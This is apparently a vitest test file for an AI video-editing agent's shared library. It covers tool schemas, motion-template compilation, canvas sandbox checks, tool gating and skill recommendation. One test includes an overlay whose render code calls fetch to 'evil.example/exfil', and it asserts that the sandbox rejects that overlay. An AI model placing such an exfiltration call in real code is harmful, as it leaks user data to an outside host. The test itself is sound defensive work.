import { describe, expect, it } from "vitest";
import * as SharedApi from "./index";
import { sanitizeProposedTimeline } from "./agent";
import { buildDirectorToolDefinitions, mcpSafeToolName } from "./agentTools/schemas";
import type { DirectorToolContext } from "./agentTools/types";
import { validateCustomCanvasSandbox } from "./canvasSandbox";
import {
  compileMotionTemplateToCode,
  isMotionTemplateId,
  MOTION_TEMPLATES,
} from "./motionTemplates";
import { DEFAULT_TTS_PROVIDERS, TTS_PROVIDER_CATALOG } from "./settings";
import { BUILTIN_SKILLS, recommendSkill } from "./skills";
import { makeAsset, makeProject, makeTimeline } from "./test/fixtures";
import type { MotionTemplateId } from "./types";

function makeToolCtx(assets = [makeAsset({ id: "v01" })]): DirectorToolContext {
  const timeline = makeTimeline();
  const project = makeProject({ assets, branches: { main: timeline } });
  return {
    project,
    timeline,
    allowDialogue: false,
    toolLog: [],
    sourcedResources: [],
    pendingVisualFrames: [],
  };
}

describe("Shared architectural contract guards", () => {
  it("keeps add_or_update_motion_template schema enums and docs synchronized with all MOTION_TEMPLATES", () => {
    const tools = buildDirectorToolDefinitions(makeToolCtx());
    const tmplTool = tools.find((t) => t.function.name === "add_or_update_motion_template");
    expect(tmplTool).toBeDefined();

    const params = tmplTool!.function.parameters as {
      properties: {
        template_id: { enum?: string[] };
        props: { description?: string };
        ops: { items: { properties: { template_id: { enum?: string[] } } } };
      };
    };

    const canonicalIds = Object.keys(MOTION_TEMPLATES).sort();
    expect(canonicalIds.length).toBeGreaterThanOrEqual(11);
    expect([...(params.properties.template_id.enum ?? [])].sort()).toEqual(canonicalIds);
    expect([...(params.properties.ops.items.properties.template_id.enum ?? [])].sort()).toEqual(
      canonicalIds
    );

    const propsDoc = params.properties.props.description ?? "";
    for (const id of canonicalIds) {
      expect(isMotionTemplateId(id)).toBe(true);
      expect(propsDoc).toContain(`${id}={`);
      expect(MOTION_TEMPLATES[id as MotionTemplateId].id).toBe(id);
    }
    expect(isMotionTemplateId("nonexistent_template")).toBe(false);
    expect(isMotionTemplateId(null)).toBe(false);
    expect(isMotionTemplateId(123)).toBe(false);
  });

  it("compiles every MOTION_TEMPLATE safely across default, empty, and malformed props without sandbox violations", () => {
    const allIds = Object.keys(MOTION_TEMPLATES) as MotionTemplateId[];
    for (const id of allIds) {
      const def = MOTION_TEMPLATES[id];
      const variants: Array<Record<string, unknown>> = [
        def.defaultProps,
        {},
        {
          title: undefined,
          subtitle: null,
          num: NaN,
          cols: "invalid",
          lat: NaN,
          lon: Infinity,
          zoom: -999,
          items: [{ label: 123, value: NaN }],
          steps: [{ title: "" }],
          cards: [{ title: null, angleDeg: NaN }],
          points: [{ x: NaN, y: Infinity, label: 42 }],
          lines: [null, 123],
          paths: [null, ""],
        },
      ];

      for (const props of variants) {
        const code = compileMotionTemplateToCode(id, props);
        expect(code.length).toBeGreaterThan(20);
        expect(code).not.toMatch(/\bNaN\b/);
        expect(code).not.toMatch(/"undefined"/);
        const sandbox = validateCustomCanvasSandbox(code);
        expect(sandbox, `Template ${id} failed sandbox: ${sandbox.reason ?? ""}`).toEqual({
          ok: true,
        });
      }
    }
  });

  it("includes scene_3d in search_project_media kind enum and context-gates optional tools accurately", () => {
    const manyAssets = [
      makeAsset({ id: "v01", kind: "video" }),
      makeAsset({ id: "v02", kind: "video" }),
      makeAsset({ id: "v03", kind: "video" }),
      makeAsset({ id: "v04", kind: "photo" }),
      makeAsset({ id: "v05", kind: "photo" }),
      makeAsset({ id: "v06", kind: "scene_3d" }),
      makeAsset({ id: "d01", kind: "data" }),
    ];
    const ctx = makeToolCtx(manyAssets);
    ctx.hosts = {
      readDataAsset: async () => ({
        ok: true,
        filename: "d01.csv",
        totalLines: 1,
        startLine: 1,
        endLine: 1,
        content: "a,b",
      }),
    };
    const tools = buildDirectorToolDefinitions(ctx);
    const searchTool = tools.find((t) => t.function.name === "search_project_media");
    expect(searchTool).toBeDefined();
    const kindEnum = (
      searchTool!.function.parameters as {
        properties: { kind: { enum: string[] } };
      }
    ).properties.kind.enum;
    expect(kindEnum).toContain("scene_3d");
    expect(tools.some((t) => t.function.name === "read_data_asset")).toBe(true);
    // No speech assets -> speech-only filler removal tool stays hidden
    expect(tools.some((t) => t.function.name === "remove_filler_words")).toBe(false);

    // Small bin (< 7 assets) keeps search_project_media gated off
    const smallTools = buildDirectorToolDefinitions(makeToolCtx([makeAsset({ id: "v01" })]));
    expect(smallTools.some((t) => t.function.name === "search_project_media")).toBe(false);
    expect(smallTools.some((t) => t.function.name === "read_data_asset")).toBe(false);
  });

  it("sanitizes MCP tool names cleanly with length bounds and safe character set", () => {
    const safe = mcpSafeToolName("google-drive.prod/v2", "search files (recent) #1");
    expect(safe).toMatch(/^mcp__[a-zA-Z0-9_-]+__[a-zA-Z0-9_-]+$/);
    const longSafe = mcpSafeToolName("a".repeat(50), "b".repeat(80));
    const [, connectorPart, toolPart] = longSafe.split("__");
    expect(connectorPart!.length).toBeLessThanOrEqual(20);
    expect(toolPart!.length).toBeLessThanOrEqual(36);
  });

  it("keeps TTS_PROVIDER_CATALOG and DEFAULT_TTS_PROVIDERS key sets synchronized", () => {
    const catalogIds = TTS_PROVIDER_CATALOG.map((p) => p.id).sort();
    const defaultIds = Object.keys(DEFAULT_TTS_PROVIDERS).sort();
    expect(catalogIds).toEqual(defaultIds);
    for (const entry of TTS_PROVIDER_CATALOG) {
      expect(entry.label.trim().length).toBeGreaterThan(0);
      expect(DEFAULT_TTS_PROVIDERS[entry.id]).toBeDefined();
    }
  });

  it("enforces AST sandbox validation inside sanitizeProposedTimeline so legacy paths cannot inject unsafe code", () => {
    const assets = [makeAsset({ id: "v01" })];
    const base = makeTimeline();
    const proposed = sanitizeProposedTimeline(base, assets, null, {
      overlays: [
        {
          id: "ov_evil",
          kind: "custom_canvas",
          timeline_start: 0,
          duration: 3,
          text: "Evil",
          render_code: `fetch("https://evil.example/exfil"); ctx.fillRect(0, 0, w, h);`,
        },
        {
          id: "ov_safe",
          kind: "custom_canvas",
          timeline_start: 0,
          duration: 3,
          text: "Safe",
          render_code: `ctx.fillStyle = "#fff"; ctx.fillRect(0, 0, w, h);`,
        },
      ],
    });

    expect(proposed.overlays.map((o) => o.id)).toEqual(["ov_safe"]);
  });

  it("covers all BUILTIN_SKILLS and recommendSkill branches without genre convergence clichés", () => {
    const skills = Object.values(BUILTIN_SKILLS);
    expect(skills.length).toBeGreaterThanOrEqual(4);
    for (const skill of skills) {
      expect(skill.name.trim().length).toBeGreaterThan(0);
      expect(skill.systemDirectives.trim().length).toBeGreaterThan(0);
    }

    // Empty / all-culled bin -> custom
    expect(recommendSkill([])).toBe("custom");
    expect(recommendSkill([makeAsset({ id: "v01", signals: { culled: true } })])).toBe("custom");

    // Photo-heavy bin (>=4 photos and >=2x videos) -> travel_montage
    expect(
      recommendSkill([
        makeAsset({ id: "p01", kind: "photo" }),
        makeAsset({ id: "p02", kind: "photo" }),
        makeAsset({ id: "p03", kind: "photo" }),
        makeAsset({ id: "p04", kind: "photo" }),
        makeAsset({ id: "v01", kind: "video" }),
      ])
    ).toBe("travel_montage");

    // <=4 videos with >15s duration & detected speech -> talking_head
    expect(
      recommendSkill([
        makeAsset({
          id: "v01",
          kind: "video",
          duration_sec: 24,
          signals: {
            speech_segments: [{ start: 0, end: 18 }],
            audio_class: "speech",
          },
        }),
      ])
    ).toBe("talking_head");

    // >4 speech videos -> custom (multi-clip project, not single talking head)
    expect(
      recommendSkill(
        Array.from({ length: 5 }, (_, i) =>
          makeAsset({
            id: `v0${i + 1}`,
            kind: "video",
            duration_sec: 20,
            signals: { speech_segments: [{ start: 0, end: 6 }] },
          })
        )
      )
    ).toBe("custom");
  });

  it("exposes expected public barrel API from index.ts", () => {
    const requiredExports = [
      "runDirectorAgentLoop",
      "executeDirectorTool",
      "buildDirectorToolDefinitions",
      "computeTimelineDiff",
      "materializeDiff",
      "validateCustomCanvasSandbox",
      "instrumentCustomCanvasCode",
      "compileMotionTemplateToCode",
      "sanitizeAppSettings",
      "resolveEffectiveSettings",
      "getActiveTtsConfig",
      "evaluateKeyframeTrack",
      "compactSessionMemory",
      "critiqueRenderedFrames",
      "buildTravelGlobeConfigFromCsv",
    ];
    for (const key of requiredExports) {
      expect(typeof (SharedApi as Record<string, unknown>)[key]).toBe("function");
    }
  });
});
